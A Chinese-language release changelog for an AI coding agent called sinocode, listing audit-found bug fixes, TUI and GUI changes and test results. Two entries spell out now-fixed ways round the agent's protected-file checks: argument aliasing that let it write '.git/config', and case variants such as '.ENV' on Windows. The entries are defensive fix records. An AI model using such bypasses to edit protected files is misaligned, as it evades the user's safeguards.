## [1.0.677] — 2026-12-21

### 修复：全面 Bug 审计（4 项确认 bug）

本轮经 4 个并行子代理非重叠广扫 + 主会话按 `文件:行号` 独立复核，只修能构造可达触发场景的确凿 bug，存疑/设计取舍项仅记录不改（详见 `docs/bug-audit-2026-12-21.md`，该文件按仓库惯例 gitignore 不入库）。

**修复项**：

- **GUI Ctrl+T 出厂键位失灵**（`gui/src/components/Layout.tsx`）：`useHotkeys({ withDefaults: false })` 的 handlers 缺 `chat.toggleThinking`，而 `useHotkeys.ts:101` 对「无 handler + 非改绑 + withDefaults=false」直接跳过——Ctrl+T 折叠思考的硬编码监听已删，出厂键位完全失效。补 handler 派发 `sinocode:toggle-thinking`。
- **渠道密钥被抹空**（`gui/src-tauri/src/config_store.rs`）：`commit_delta_at` 的 `delta.is_empty()` 早退分支直接返回磁盘重读后的 `after`，跳过 `hydrate_secrets`，把内存里已回填的渠道密钥抹成空串（设置页密钥框变空、渠道桥拿空 secret 不重启桥）。早退分支补齐回填。
- **整轮记忆注入归零**（`crates/sinocode-core/src/persistent_memory.rs`）：只读检索路径 `inject_context_budgeted` 用 `increment_reference(id)?` 更新统计副产物，记忆库只读/磁盘满/SQLITE_BUSY 时把整次检索拖成 Err，调用方 `Err(e) => None` 令本轮记忆注入归零。降级为 best-effort + `debug!`。
- **TUI 光标越界 panic**（`crates/sinocode-cli/src/tui.rs`）：`drain_follow_up` 覆盖 `input` 未同步 `cursor_position`（字节偏移）；本地命令在途等分支提前返回不清 input，旧草稿光标超出新 input 长度，下一次 `insert_char` 越界 panic。覆盖前清选区、覆盖后同步光标到末尾。

**验证**：

- 靶向回归测试 4 项全绿：CLI 行为测试 `drain_follow_up_syncs_cursor_after_overwriting_input`、core 契约 `inject_context_reference_count_is_best_effort`、src-tauri 契约 `noop_mutation_hydrates_secrets`、GUI `LayoutViewSwitch.test.tsx` 更新 Ctrl+T 断言。
- `cargo clippy -p sinocode-cli -p sinocode-core --all-targets -- -D warnings`：通过。
- `cd gui && npm run typecheck`：通过；`npm test`：98 文件 / 927 用例通过（1 skipped）。
- preflight 门禁（CI 同参 lint + Linux cfg + 接线/体积棘轮）：12 项全绿。

## [1.0.676] — 2026-12-21

### 新增：GUI 侧 Ctrl+T 折叠/展开思考内容（与 TUI 同源）+ 鼠标点击单独展开某条思考

**问题**（2026-12-21 用户反馈）：GUI 无法像 TUI 那样用 Ctrl+T 显示/关闭思考内容显示，
也不能鼠标点击单独展开某一项思考内容。

**改动**：

- **快捷键注册表**（`utils/hotkeys.ts`）：新增 `chat.toggleThinking` 动作，默认 `Ctrl+T`
  （与 TUI 同源：只影响展示，模型照常推理）；原 `search.symbols`（工作区符号）默认键位
  由 `Ctrl+T` 让位为 `Ctrl+Shift+O`。`useHotkeys` 的 `runDefaultAction` 增加
  `sinocode:toggle-thinking` 事件分发；`Layout.tsx` 硬编码的 Ctrl+T 符号搜索同步改为
  Ctrl+Shift+O（符号搜索弹窗/命令面板/快捷键提示文案一并更新）。
- **ChatPanel**（`ChatPanel.tsx`）：新增 `hideThinking`（全局折叠态，跨会话保留，同 TUI 的
  `app.hide_thinking`）与 `expandedReasoningIds`（全局折叠时被鼠标单独展开的消息下标集合，
  同 TUI 的 `expanded_thinking`）。监听 `sinocode:toggle-thinking` 事件；全局切换、切会话、
  `/resume`、回放都清空单条展开集合。`/thoughts` 在 GUI 经后端 `slash-ui`
  （`action=toggle-thinking`）转发到同一事件，与 Ctrl+T 同源。
- **ReasoningBlocks**（`chat/markdown.tsx`）：与 TUI 同源的两级控制。全局折叠（`hidden`）时：
  流式中连标题/正文一起隐藏（「思考中」状态行由 Footer 保留）；已完成只显示一行折叠占位
  `🧠 思考（已折叠 · N 字 · 点击展开，或 Ctrl+T）`（非空白字数，同 TUI 口径），点击展开
  这一条、标题行点击收起，不影响其他条目。默认展开态不再按长度自动折叠（折叠统一走
  Ctrl+T / `/thoughts`，与 TUI 一致）；`reasoningPreviewLen` 仍控制流式尾部实时预览长度。
- **MessageItem**：`hideThinking` / `expandedReasoningIds` / `onToggleReasoningExpand` 透传并
  补进 memo 比较器。
- **i18n**：新增 `chat.reasoning.*` 中英文案；`useI18nOptional` 的静态回退 `t` 补齐插值
  （此前仅包 ThemeProvider 的渲染里会原样出现 `{chars}`）。
- 其它文案：`thinkingTips.ts` 的「Ctrl+T 搜索工作区符号」改为「Ctrl+T 折叠/展开思考内容」；
  `/hotkeys`（`gui/src-tauri/src/commands/slash.rs`）与 `slash_catalog.rs` 的 `/thoughts`
  描述同步为 GUI/TUI 同源。
- **旧配置迁移**（`useHotkeys.ts`）：改动前保存过 `gui_hotkeys` 的用户若仍带旧默认
  `search.symbols=Ctrl+T`，该条会覆盖新默认并抢走 Ctrl+T（注册表顺序在前）——挂载时
  仅清理值仍是 `Ctrl+T` 的这条旧默认，用户其它自定义值不动。
- **`/thoughts` 路由**（`gui/src-tauri/src/commands/slash.rs`）：新增 `Route::Thoughts`
  走 `slash-ui` 的 `toggle-thinking` 动作转发到前端，与 Ctrl+T 同源；`/help` 详情对
  `/thoughts` 不再报「未接入」。清屏/回滚（`sinocode:clear-chat` 事件与 `slash-ui`
  `clear-chat`）清空单条展开集合。

**验证**：

- `npm run typecheck` 通过。
- `npm run test`：98 passed / 1 skipped（923 tests passed），含新增
  `ChatPanel.thinkingFold.test.tsx`（Ctrl+T 事件折叠/展开、点击单条展开/收起与多条隔离、
  `/thoughts` slash-ui 同源、清屏清空单条集合）、`ReasoningBlocks.test.tsx` 重写（全局折叠
  占位、单条展开、流式隐藏）、`useHotkeys.test.ts`（Ctrl+T 唯一归属、符号搜索让位
  Ctrl+Shift+O、旧配置迁移、输入框内生效）、`LayoutViewSwitch.test.tsx`（Ctrl+Shift+O
  打开符号搜索、Ctrl+T 不再被 Layout 拦截）。
- `npm run test:e2e`：15 passed。
- `pwsh ./scripts/check-wiring.ps1` 通过；`cargo check -p sinocode-gui`、`cargo test -p sinocode-gui --lib slash`（26 passed）通过。

## [1.0.675] — 2026-12-21

### 修复：TUI 插话回显钉在对话区最底 → 按插入点锚定，输出增长时自然上移

**问题**（2026-12-21 用户反馈）：生成中插话后，本端插话回显气泡一直固定在对话区
最底下、占用显示空间，新输出在它上方继续流；期望气泡停在「插入会话中的位置」，
随输出自动向上走。

**根因**：`App.interjections` 是「本端临时回显」，只在 `chat_doc::build_live_tail`
（流式尾部）每帧拼在对话最尾渲染。权威历史里的插话是 `user_injected` 协议包装消息，
展示层按注入标记跳过、等 `MessagesSynced` 后由 `push_interject_rows` 在正确历史位置
重画——在那之前气泡只能停在尾部。

**修复**：

- `InterjectionEcho { text, anchor }`（`tui.rs`）：`anchor` = 插话时的展示消息下标
  （`display_message_count()` 口径）。回复正在流式（`InferenceStart` 已到、尚未落进
  `messages`）时锚点 +1——core 先提交这条回复、下一个迭代边界才注入插话，气泡应排在
  这条回复之后（否则会画到回复之前）。
- `InferenceStart` 透出为 `AppEvent::InferenceStarted` 维护 `reply_in_flight`
  （`engine_adapter.rs` / `tui.rs`）；`StreamDone` / `InferenceComplete` / 停止 / 出错 /
  换会话 / 清屏 / `MessagesSynced` 复位。
- `build_live_history`（`chat_doc.rs`）在展示下标 `anchor` 的消息之前用
  `push_interject_rows` 画气泡（前缀消费、每条只画一次；不改 `display_messages()`
  口径，工具卡片 `msg_index` 不漂移）。
- `build_live_tail` 只画锚点尚未落进历史段的那部分，并按锚点相对「下一条展示消息」
  分组：`anchor <= next_idx` 画在流式内容之上（新 token 在气泡下面长），
  `anchor > next_idx` 画在流式内容之下（回复进行中插话）。
- 缓存键：`interjection_signature()` 改为 `(条数, 总字节, 锚点之和)` 并进
  `LiveHistoryKey` 与 `ChatCacheKey`，避免锚点/内容变动时历史段不重建。

**验证**：

- 新增回归：`interjection_echo_anchors_to_insert_point_as_output_grows`（气泡停在插入点、
  后续输出在下方生长）、`interjection_echo_during_streaming_lands_after_inflight_reply`
  （在飞回复之后落位、新流式输出在其下）、`interject_anchor_reserves_slot_for_inflight_reply`
  （锚点 +1 与 `reply_in_flight` 复位）、`inference_start_is_forwarded_for_interjection_anchor`
  （事件接线）。
- `cargo test -p sinocode-cli`：815 passed / 0 failed / 1 ignored。
- `pwsh ./scripts/preflight.ps1`：12 项全绿（542s，含 Linux cfg clippy 与接线棘轮）。

## [1.0.674] — 2026-12-20

### 修复：落盘停滞守卫——等待子代理/审批期间不再计入墙钟

**问题**：2026-12-20 16:48 会话以
「任务要求落盘，但连续 2932s 只读探索、尚未修改任何文件。已给出收敛提示仍无落笔，
任务已自动停止」结束，但该提示是假的——模型一次收敛提示都没收到。

**根因（三处口径问题，不是阈值问题）**：

1. **越级止损**：`mutation_stall_action` 只看 `elapsed_secs`，跨过 4× 阈值直接
   返回 `Stop`；`advisory_sent` 仅用于抑制 `Advise` 重复。于是「一次提示都没有」
   也能止损，用户看到「已给出收敛提示仍无落笔」与实际不符。
2. **阻塞段计入墙钟**：4 个只读审计子代理在飞 → 主代理输出收尾文本 →
   `Responding` 的 `wait_async_tools_at_settlement` 阻塞 **3228s** → 批次回填后
   第一次迭代 `elapsed` 从 0 一步跳到 **2932s** → 直接命中 4× 阈值。等待子代理
   干活的时间被当成了「模型只读空转」。审批等待（`WaitingApproval`）同属这一类。
3. **推进判定过窄**：旧口径只在「首次成功写操作」或「后台回填」时复位墙钟。
   按用户口径（2026-12-20）「只要有推进就算有推进」——推理在深入（未复述更早
   轮次方案）、只读探索读到**此前没查过**的目标且结果有信息量，都是真实推进。

**修复**：

- `crates/sinocode-core/src/agent/heuristics.rs`
  - `mutation_stall_action` 增加 `directive_sent` 参数，把「先提示 → 再强指令 →
    最后止损」写成硬约束：提示与强指令未投递时绝不 `Stop`，越级到达高阈值时
    按顺序补发最靠前的一档。
  - 新增 `readonly_targets_of` / `mutation_progress_fingerprint`：把「新推理内容」
    与「新只读目标 + 有信息量结果」折算成推进指纹（纯函数，复用
    `reasoning_has_new_content` / `recent_tool_results_are_informative` /
    `readonly_call_target`，不另立口径）。
- `crates/sinocode-core/src/agent/run_loop.rs`
  - 推进指纹在 **`Inferring` 分支内、`step_decide` 之前**计算：`last_inference_tool_calls`
    会被 `step_decide` `take()` 掉，放在循环顶部读到的恒为 `None`（第一版实现就是
    这样成了假接线，读新文件永远不算推进）。指纹变化即复位墙钟与提示档位
    （`mutation_stall_seen_targets` 记录已查目标，超过 4096 条清空以限内存）。
  - `Responding` 等待后台任务、`WaitingApproval` 等待审批这两段阻塞时长从
    「无落盘」墙钟里扣除，并复位提示档位——等待别人干活不是模型空转。
  - 两处每轮重复计算收成一次：① `reasoning_has_new_content` 要对最多 8 条 × 48K
    字符的推理做 shingle 哈希（约 38 万次），低产出守卫与落盘停滞守卫此前各算一次；
    现在按需算一次共用，两个守卫都关闭时零开销。② `readonly_targets_of` 会对
    `run_command` 做命令族归一，此前在指纹判定与「已见目标」更新里各调一次；
    现在提取一次共用（`mutation_progress_fingerprint` 改收 `&[String]`）。

**回归**：

- `mutation_stall_never_stops_without_prior_notices`（2932s 越级时只 Advise →
  再 Direct → 两档都发过才 Stop）。
- `mutation_progress_fingerprint_detects_reasoning_and_new_targets`（新目标 +
  有信息量算推进；重复读同一目标不算；`reasoning_progress` 为 false 时不得凭推理复位）。
- `blocking_batch_wait_does_not_trip_mutation_stall`（端到端：阈值 1s、批次 5s
  完成，旧实现回填后立刻 Stop；修复后正常收尾。变异验证：去掉扣减即精确失败）。
- `readonly_exploration_of_new_targets_is_progress`（端到端：30 轮各读一个新文件、
  全程不写盘、累计墙钟远超 4× 阈值仍正常收尾；用例持 `test_batch_lock` 串行，
  避免并行 CPU 争用把单轮推理拉长造成假失败。变异验证：把推进判定置为
  `if false` 即精确失败于「连续 4s 只读探索…已自动停止」）。
- `test_mutation_stall_action_escalates` 同步新增 `directive_sent` 维度。

**验证**：`cargo test -p sinocode-core --lib` 2823 passed（连跑 3 次稳定）；
`cargo clippy -p sinocode-core --lib --tests -- -D warnings` 通过；
`cargo check -p sinocode-cli -p sinocode-gui --lib` 通过；
`check-wiring.ps1` 200 条契约 0 失败。

### 修复：全面审计（r3）确认的 6 项 bug

详见 `docs/bug-audit-2026-12-20-r3.md`。

- **TUI `Alt+Y` 轮换粘贴 panic（高）**：`yank` 记录的是插入前的字节区间，用户随后
  编辑会让 `range.end` 落进多字节字符内部；旧实现只校验 `range.start` 的字符边界，
  `self.input[range.clone()]` 直接 panic（`byte index N is not a char boundary`），
  整个 TUI 崩掉。现在两端都校验，失效时清 `last_yank` 并提示「已编辑过，Alt+Y 轮换不可用」。
  回归：`alt_y_with_range_end_inside_multibyte_char_does_not_panic`。
- **极小终端下输入框渲染 panic（高）**：终端总高放不下「对话区最小 5 + 输入框 3 +
  状态栏 1」时，垂直布局把输入框矩形推到 frame 之外，而引导符/占位提示/光标都按
  `area.y + 1` 绝对定位写入 → ratatui Buffer 索引 panic（终端一缩小 TUI 就崩）。
  `render_input_box` 入口先 `area.intersection(f.area())` 夹进 frame，不足
  「上下边框 + 1 行内容」时只返回几何、不绘制。
- **补全菜单 u16 下溢（中）**：`rows = total.min(MENU_MAX_ROWS).min(rect.y).max(1)`
  先夹 `rect.y` 再 `.max(1)`，破坏 `rows <= rect.y` 不变量；`rect.y == 1` 时
  `underline = y - 1` 在 u16 下溢（debug panic / release 画出 y=65535 的矩形）。
  改为 `rect.y < 2` 直接不画、`rows = total.min(5).min(rect.y - 1)`。
  以上两项回归：`completion_menu_survives_tiny_terminal_heights`（高度 1..=6 跑真实
  `ui()` 管线；修复前高度 1 即 panic）。
- **检查点索引并发写静默丢失（中）**：`atomic_write_json` 用固定临时名
  `path.with_extension("json.tmp")`，而 `create_checkpoint_background` 由
  `tokio::spawn` 并发执行、各自 `save_index()` → 抢写同一 tmp：先完成的 rename 走它，
  后完成的 rename 找不到源文件返回 Err，极端交错下还会把别人的半截内容 rename 成正式文件。
  临时名改 `json.tmp.{pid}.{seq}`（`TMP_WRITE_COUNTER`），与 `session_store` 同口径。
  回归：`test_atomic_write_json_concurrent_writers_do_not_collide`（32 并发：零失败、
  最终内容为某次完整结果、无残留 tmp）。
- **UNC 工作区全部文件操作报 PermissionDenied（中）**：`strip_verbatim_prefix` 只剥
  `\\?\`，对 `canonicalize` 网络共享得到的 `\\?\UNC\srv\share\…` 剥完变成
  `UNC\srv\share\…`（既非 UNC 也非盘符），与模型传入的 `\\srv\share\…` 永远比不上。
  改为先按 `\\?\UNC\` 剥并还原成 `\\srv\share\…`，与 `file_mutation_queue.rs` 对齐。
  回归：`test_strip_verbatim_prefix_restores_unc_paths`。
- **GUI 消息卡片 memo 漏比字段（中）**：比较函数漏比 `msgFocused` / `selfCorrected` /
  `conflictFiles`，而三者变化都**不改 `item` 引用**——`#msg-<id>` 跳转高亮画不出、
  失败工具被同工具成功调用覆盖后仍停在红色「失败」、文件冲突提示不出现。补齐三字段；
  `conflictFiles` 用新增 `sameConflictFiles` 做内容比较（父级 `?? []` 每次新建数组，
  引用比较会让 memo 永久失效）。

**验证**：`cargo check -p sinocode-cli -p sinocode-core -p sinocode-tools --all-targets`
通过；`cargo clippy`（三 crate，`--all-targets -D warnings`）通过；`cargo fmt --all --check`
通过；`cargo test -p sinocode-cli tui::` 492 passed、`-p sinocode-core checkpoint::`
43 passed、`-p sinocode-tools executor::` 444 passed；GUI `npm run typecheck` 0 错、
`npm run test` 97 文件 / 911 测试通过。

### 改进

- **TUI 底部「子代理工作」面板**：子代理此前在 TUI 上完全不可见（`Subagent*` 事件被适配层
  `_ => {}` 静默丢弃）。现在输入框之下、状态栏之上按子代理各占一行：
  `⠹ explore-2 · read_file src/a.rs · 2/6 · 12s`——spinner 随 80ms 动画帧转动、动作每轮
  工具调用更新、本批 `completed/total`、本行已耗时；数据只读 `SubagentStep`/
  `SubagentProgress` 两个展示事件（不进对话历史、不影响模型上下文）。完成即移除该行，
  全部完成时面板收成 0 行、整帧输出与没有该面板时逐字一致。为让行在「首个推理」
  （常达数十秒）期间就出现，core 在子代理启动时补发一条「启动」步骤事件
  （`subagent/impl_loop.rs`，同样不持久化、不进上下文）。
  回归：`subagent_panel_rows_upsert_and_finish` / `subagent_panel_clears_when_turn_finishes` /
  `subagent_panel_sits_between_input_and_status_bar`（位置：输入框下边线之下、状态栏之上，
  移除后整帧逐字一致）/ `subagent_step_and_progress_reach_app`（适配层映射）。
- **TUI 思考内容折叠/展开（Ctrl+T + `/thoughts`）**：快捷键 Ctrl+T 与新增的 `/thoughts`
  同源切换。折叠后对话流与实时区不再绘制思考正文（模型照常推理、`reasoning_content`
  仍随消息持久化），历史消息保留一行 `🧠 思考（已折叠 · N 字 · 点击展开，或 Ctrl+T）`
  占位，实时段保留「思考中」状态行；状态栏 flash、`/hotkeys` 文案与帮助提示同步改为
  「折叠/展开」。命名避让：`/thinking` 已是 `/think`（推理强度）的别名，本命令用
  `/thoughts`，并有回归断言守住该别名不被抢走。
  回归：`thoughts_command_toggles_history_reasoning`（折叠隐藏正文、保留占位、正文不受
  影响、再切换恢复；同时断言 `/thinking` 仍归 `/think`）。
- **TUI 鼠标展开单条思考**：全局折叠时，每条带思考的消息画一行
  `🧠 思考（已折叠 · N 字 · 点击展开，或 Ctrl+T）`；鼠标点这一行只展开该条
  （标题变 `已展开 · 点击收起`，再点收起），其他消息保持折叠，且点行不启动文本选区。
  单条展开按展示消息下标记在 `expanded_thinking`，并入归档段/实时历史段缓存键；
  全局 Ctrl+T / `/thoughts` 切换、换会话、上下文压缩、回滚与清屏都会清空它。可点击行沿用
  卡片同一套「逻辑行 → 物理行」映射（`ChatDocument::thinking_rows`，`finish_document` 换算）。
  回归：`clicking_collapsed_thinking_expands_only_that_message`（只展开点击那条、
  不启动选区、再点收起后逐字回到折叠视图）。

### 验证

- `cargo test -p sinocode-cli --bin sinocode` 807 passed；
  `cargo test -p sinocode-core --lib subagent` 136 passed；
  `cargo clippy -p sinocode-cli --all-targets -- -D warnings` exit 0；
  `rustfmt --check`（改动文件）exit 0；`check-wiring.ps1` 0 失败。
- 思考折叠：`cargo test -p sinocode-cli --bin sinocode` 808 passed；
  `cargo clippy -p sinocode-cli -p sinocode-core --all-targets -- -D warnings` exit 0。
- 鼠标展开单条思考：`cargo test -p sinocode-cli --bin sinocode` 809 passed；
  `cargo clippy -p sinocode-cli --all-targets` 无告警。

## [1.0.673] — 2026-12-20

第四轮全面 bug 审计（4 个并行只读子代理广扫 + 主会话按 `文件:行号` 逐条复核，
审计记录见 `docs/bug-audit-2026-12-20-r2.md`）。口径「确定是 bug 才修」：确认并修复 4 项，
逐项配回归测试；其余广扫候选判为存疑/设计取舍/需独立立项，只记录不改。

### 修复项

- **A（POSIX 更新误报已应用）**：`crates/sinocode-cli/src/updater.rs` `apply_pending_update_at`
  POSIX 分支 copy/rename 均失败时只 `warn!` 保留 staging，却未 `return`，继续走到尾部 `Some(version)`
  → 上层误报「更新已应用」但新 exe 从未落盘，重启仍是旧版；Windows 分支同场景正确返回 `None`。
  失败分支补 `return None` 与 Windows 对齐。回归：`updater.rs` 源码契约测试。
- **B（运行中工具卡片实时输出不刷新）**：`crates/sinocode-cli/src/tui.rs` `card_signature` 10 元组
  漏掉 `output_tail`——`ToolOutputDelta` 只 push `output_tail`，脏标记渲染判定「无变化」跳过重绘，
  流式输出永远画不出来（`render_card.rs` 确实渲染它）。签名扩为 11 元组并累加 `output_tail` 长度，
  同步 `ChatCacheKey.cards` 与所有构造点。回归：`render_tests.rs` 行为测试。
- **C（并发下载误报完成）**：`gui/src/services/update.ts` `downloadUpdate` 并发守卫在 downloading 时
  直接返回 `_downloadState.exePath`（此刻仍为空串）→ 周期检测与手动下载并发时第二个调用方拿到 `""`
  误报「下载完成」。改为模块级 `_inflightDownload` 缓存进行中的 Promise，并发调用共享同一 Promise，
  都 await 到真实路径。回归：`update.test.ts` 并发下载共享 Promise 测试。
- **D（配置保护别名绕过）**：`crates/sinocode-core/src/agent/hooks_sandbox.rs` `check_config_protection`
  对 `edit_file`/`delete_file` 只查 `args["file_path"]`，而执行器 `get_path_arg` 优先取 `path` 且接受
  `path`/`file_path`/`file` 多别名；同时传 `path=".git/config"` 与 `file_path="ok.txt"` 时保护看后者放行、
  执行侧写前者，绕过受保护文件。改复用 `ToolExecutor::path_arg_values(args)` 遍历全部别名。
  回归：`hooks_sandbox.rs` 源码契约测试。

### 改进

- **TUI 欢迎页空闲重播间隔 3 分钟 → 30 秒**：`crates/sinocode-cli/src/pixel_logo.rs`
  `IDLE_REPLAY` 由 `Duration::from_secs(180)` 改为 `Duration::from_secs(30)`——打开后
  暂时无任务输入/输出时，启动徽标动画的重播间隔由 3 分钟缩短为 30 秒，动态展示更容易
  看到。触发语义不变：仅欢迎页空态触发、任意用户输入重置计时、重播即刷新空闲基准防连播。
  回归：`splash_replays_after_thirty_seconds_idle_at_welcome` 与
  `splash_input_resets_idle_clock` 改按 `IDLE_REPLAY` 常量断言（此前写死 179/180/181s，
  再调间隔就会失效）。
- **TUI 欢迎页第 15 秒「左右转眼」**：在 30 秒空闲周期的正中间补一次动态反馈——静止
  满 15 秒（`IDLE_LOOK = IDLE_REPLAY / 2`）时两只 2×2 眼睛整体左右平移
  （`look_grid`，8 帧 × 120ms ≈ 1s：原位 → 看左 3 帧 → 看右 3 帧 → 回正），第 30 秒
  仍按原逻辑重播整段启动动画。实现要点：`look_grid` 是独立帧源，不并入
  `ANIM_FRAME_COUNT`（否则 REPL 横幅会多 8 帧）；状态机新增 `look` / `look_shown`，
  每 30 秒周期只转一次、任意输入重置、重播优先于转眼（时钟跳变时不会两套帧同时画）；
  `render.rs` 按「启动动画 → 转眼 → 静态」三态选帧。
  回归：`splash_looks_left_right_at_half_idle_once_per_cycle` /
  `splash_look_only_in_welcome_state` / `splash_input_resets_look_clock` /
  `look_grid_shifts_eyes_only` / `look_render_keeps_banner_shape` /
  `welcome_splash_renders_idle_look_frames`（渲染级：只改眼睛所在一行、恰好 4 个字符格变化）。
- **GUI「正在压缩上下文...」改为文字左右滑动**：原金色光线扫字不明显（用户反馈），改为纯位移动效——
  一个循环 5 秒：左移 50px（0%→25%）→ 右移 100px（25%→75%，从 -50px 到 +50px）→ 回到原位
  （75%→100%）；只动 `transform`，不触发布局重排，文字保持主题金色（`--compaction-text-gold`），
  `prefers-reduced-motion` 下退回静态警告色。旧扫光类 `compaction-progress-shimmer`、关键帧
  `compaction-gold-sweep` 与 `--gold-sweep-*` 变量一并移除，避免两套动效并存。
  回归：`compactionProgress.test.ts` 源码契约（5s / ±50px / 阶段百分比 / 旧扫光不得回潮）、
  `message-item.test.tsx` 类名断言；Chromium 实测 0/1.25/2.5/3.75/5s 五个时点位移
  0 / -50 / 0 / +50 / 0 px（`ease-in-out`，5s）。

### 验证

- `cargo check -p sinocode-cli -p sinocode-core --all-targets`：exit 0。
- `cargo test` 三项 Rust 回归各 1 passed；`gui npm run typecheck` exit 0；`gui npm run test` 96 文件/908 测试通过。
- 修复复查发现并修正两处测试自身问题：A 测试中文字符字节边界 panic（改按字符取窗口）、
  C 测试 `vi.restoreAllMocks` 清掉 listen mock 致 `onProgress is not a function`（测试内恢复 listen mock）。
- 空闲重播间隔调整：`cargo test -p sinocode-cli --bin sinocode -- welcome_splash look pixel_logo`
  28 passed，整个 `--bin sinocode` 套件 803 passed；`cargo clippy -p sinocode-cli --all-targets -- -D warnings`
  exit 0。
- GUI 压缩提示动效：`gui npm run typecheck` exit 0；`gui npm run test` 97 文件 / 911 测试通过
  （另 1 文件 / 1 测试 skipped）；Chromium 实测位移曲线 0 / -50 / 0 / +50 / 0 px。

## [1.0.672] — 2026-12-20

第三轮全面 bug 审计（4 个并行只读子代理广扫 + 主会话逐条按 `文件:行号` 复核，
审计记录仅本地留存、不随仓库发布）。口径「确定是 bug 才修」：广扫确认并修复 7 项（A–G）、
会话实证追加修复 1 项（H），逐项配回归测试；8 项存疑/设计取舍只记录不改。

### 修复项

- **A（配置热重载桥密钥被清空，桥永久断）**：`gui/src-tauri/src/state.rs` 上一轮只把
  `hydrate_secrets` 回填到内存 config（`reload_cfg`），但飞书/QQ 桥仍取磁盘读回的
  `new_config.general.*_app_secret`——落盘前 `strip_secrets_in_value` 已把密钥写成空串，
  任一 config.toml 变更都让桥拿到空 secret、`reload_config` 只停不启，永久断到重启 App。
  桥配置改从 hydrate 后的 `reload_cfg` 取密钥。回归：`state.rs` 源码契约测试。
- **B（CLI 自定义命令完全失效）**：`crates/sinocode-cli/src/slash/mod.rs` 中
  `SlashCommand::parse` 对任意 `/xxx` 恒返回 `Some(Custom)`，原自定义命令执行体放在
  `else if let Some(custom_cmd)` 分支——该分支永远不可达，自定义命令既不渲染也不执行、
  未识别命令零输出。改为在 `Custom` 分支内联查 `session.custom_commands` 并执行，未命中才报
  未知命令。回归：`slash/mod.rs` 源码契约测试。
- **C（改名 + 改设环境变量时凭据失效）**：`crates/sinocode-core/src/credentials.rs`
  `sync_after_upsert` 在 `plaintext_key_cleared=true` 时先清空新名密钥，随后 `renamed_from`
  分支又把旧名明文搬到新名——「凭证文件优先级最高」让环境变量配置永远不生效。改名迁移仅在
  非 `plaintext_key_cleared` 时执行（旧名条目照常清理）。回归：`credentials.rs` 单测。
- **D（推荐模式受保护文件大小写绕过）**：`crates/sinocode-tools/src/executor/impl_core.rs`
  `is_protected_file_hit` 仍为大小写敏感字面比较；Windows 文件系统大小写不敏感，
  `.ENV`/`.Git/config` 与受保护项指向同一文件却漏判（sandbox 侧 `permission.rs` 的
  `windows_path_key` 已有归一化，两侧口径分裂）。Windows 下按同口径归一化（大小写/尾点/ADS）
  后比较，后缀匹配改逐组件比较。回归：`impl_core.rs` 跨平台基线 + Windows 变体测试。
- **E（新建文件大小写敏感查重致覆盖）**：`gui/src/components/FileTree.tsx` 新建文件查重
  `e.name === trimmedName` 大小写敏感；Windows/macOS 大小写不敏感文件系统上，已有
  `readme.md` 时新建 `README.md` 通过查重 → `write_file` 裸写覆盖截断已有文件。查重改大小写
  无关比较。回归：`FileTree.newFile.test.tsx` 交互测试。
- **F（Goal Gate 编号误判放行）**：`crates/sinocode-core/src/agent/task_completion.rs` 逐项点名
  豁免用无词边界 substring 匹配编号，`p1-1` 命中 `p1-10`、`#1` 命中 `#11` → 未完成项被误判
  「已交代」。编号匹配加词边界（空 id 返回 false）。回归：`task_completion.rs` 单测。
- **G（resume 已压缩会话归档段不显示）**：`crates/sinocode-cli/src/tui.rs` `sync_chat_cache`
  生产路径只 `truncate` doc 旧前缀、从未把 `archived.rows` 拼进去（`combine()` 仅测试可用），
  resume 已压缩会话或 resize 时归档段整段丢失。history_changed 时清空三段后按
  `archived + live(+偏移)` 重建，与 `combine()` 同口径。回归：`render_tests.rs` resume 场景测试。
- **H（阻塞批次在飞时提醒冲突致空转）**：`crates/sinocode-core/src/agent/step_prompt.rs` 从第 2 轮起
  无条件注入「自主循环…任务未真正完成前不要停止」提醒；当阻塞型后台任务（并行子代理批次）在飞时，
  批次协议要求「结束本轮回复、等自动回填」，Task/Goal Gate 也按同口径放行收尾——两条相反指令让模型
  反复查询批次、实测 52 轮不收尾、白烧 token 与墙钟。阻塞批次在飞时不注入该提醒，出清后自动恢复。
  回归：`tests/part1.rs` 两例（无阻塞任务时保留提醒 / 阻塞批次在飞时抑制提醒）。

### 验证

- 7 项回归测试逐项通过（A/B/C/D/F/G 后端 + E 前端），逐项证据见本轮本地审计记录。
- 复查发现并修正 A/B 源码契约测试的字符串自指问题（假失败/假通过），改拼接构造 needle 后重跑通过。
- H 追加回归：`test_autonomous_loop_reminder_injected_without_blocking_batch` /
  `..._suppressed_while_blocking_batch_in_flight` 与 `test_goal_gate_allows_stop_while_blocking_batch_in_flight`
  共 3 passed；`cargo clippy -p sinocode-core --all-targets -- -D warnings` exit 0。
- Linux 全量回归曾因 `tui::tests::send_message_sends_the_bare_model_to_the_bound_provider` 假失败：
  该测试 `App::new` 默认 `project_dir="."`，在含大量 `.sinocode/` 历史状态的项目根下，异步引擎初始化
  拖过 64×50ms 轮询窗口，provider 从未被调用（`sent=None`）。决定性证据：同一基线二进制 CWD=`/tmp`
  0.24s 通过、CWD=项目根 3.41s 失败；全量回退源码后仍失败，确认与 A–H 改动无关，属测试隔离缺陷。
  测试内将 `project_dir` 隔离到空 tempdir，Linux 靶向重跑 0.24s 通过。
- 提交前 `preflight.ps1 -Full` / `check-wiring.ps1` / 前端全量回归见发布记录。

### 追加修复（GUI Diff 窄容器行号）

- **窄宽度 Diff 预览出现两列行号（用户反馈）**：`gui/src/components/Editor.tsx` 的 DiffEditor
  在宽度 ≤ Monaco 内联断点（900px）时自动降级为 inline，inline 视图默认并排画
  「原始 / 修改」两列行号——4 位行号看起来像 `12341234`，5 位会越界/重叠。现在用
  ResizeObserver 量 DiffEditor 容器宽度，窄时向 `diffEditorDisplayOptions` 传 `diffNarrow`
  （映射为 Monaco `compactMode`，隐藏 inline 的原始侧行号），拉宽后自动恢复左右两列；
  显式锁定 `renderSideBySideInlineBreakpoint = 900`，保证阈值与量宽度一致。
  回归：`editorDisplayOptions.test.ts`（断点/选项映射）+ `Editor.diffNarrow.test.ts`
  （Editor 接线），7 passed；`npm run typecheck` exit 0；前端全量 908 passed / 1 skipped。

### 追加调整（文件树图标/行距，用户反馈）

- **文件树图标偏大、行距偏宽**：`gui/src/components/FileTree.tsx` 列表行图标 16→12px（-25%），
  行高 25.5→23px（约 -10%，`py-[3px]`→`py-[2px]` + `leading-[19px]`）；`gui/src/index.css`
  对 `.file-tree-panel svg` 统一描边 1.35（约 -1/3），`.file-tree-row > svg` 固定 12px。
  顶部工具栏图标保持 14px 控制尺寸、仅同步细描边；项目根目录行保持 14px 层级。
